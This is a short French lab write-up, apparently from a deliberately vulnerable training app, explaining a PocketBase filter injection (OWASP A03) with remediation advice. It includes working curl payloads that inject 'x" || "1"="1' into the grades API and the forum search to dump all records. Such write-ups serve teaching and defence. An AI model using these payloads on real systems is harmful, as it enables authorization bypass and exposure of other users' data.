# Faille 15 — Injection de filtre PocketBase — *aucun flag*

**OWASP :** A03:2021 – Injection

## De quoi il s’agit
Une entrée utilisateur concaténée dans une **chaîne de filtre** PocketBase
sans sanitisation, ce qui permet à un attaquant d’injecter de la syntaxe de
filtre (une injection de type NoSQL).

## Comment la faille fonctionne
```bash
# sortir du filtre -> dump de toutes les notes, quel que soit l'étudiant
curl -s -b "session=<session valide>" --get "http://localhost:4942/api/grades" \
     --data-urlencode 'student=x" || "1"="1'
# recherche du forum : le même tour renvoie tous les posts
curl -s --get "http://localhost:4942/forum" \
     --data-urlencode 'search=zzz" || "1"="1'
```
`/api/docs-internal` documente même le sink.

## Conséquences
Contournement d’autorisation sur le filtrage des enregistrements ; énumérer
les enregistrements d’autres utilisateurs et, via la traversée de relations
dans le filtre, atteindre des champs qui devraient être masqués.

## Comment cela aurait pu être évité (remédiation)
- Utiliser des filtres PocketBase **paramétrés** :
  `filter="student={:id}", {"id":...}`.
- Ne jamais concaténer une entrée utilisateur dans une chaîne de filtre ;
  appliquer les règles d’API des collections côté serveur.
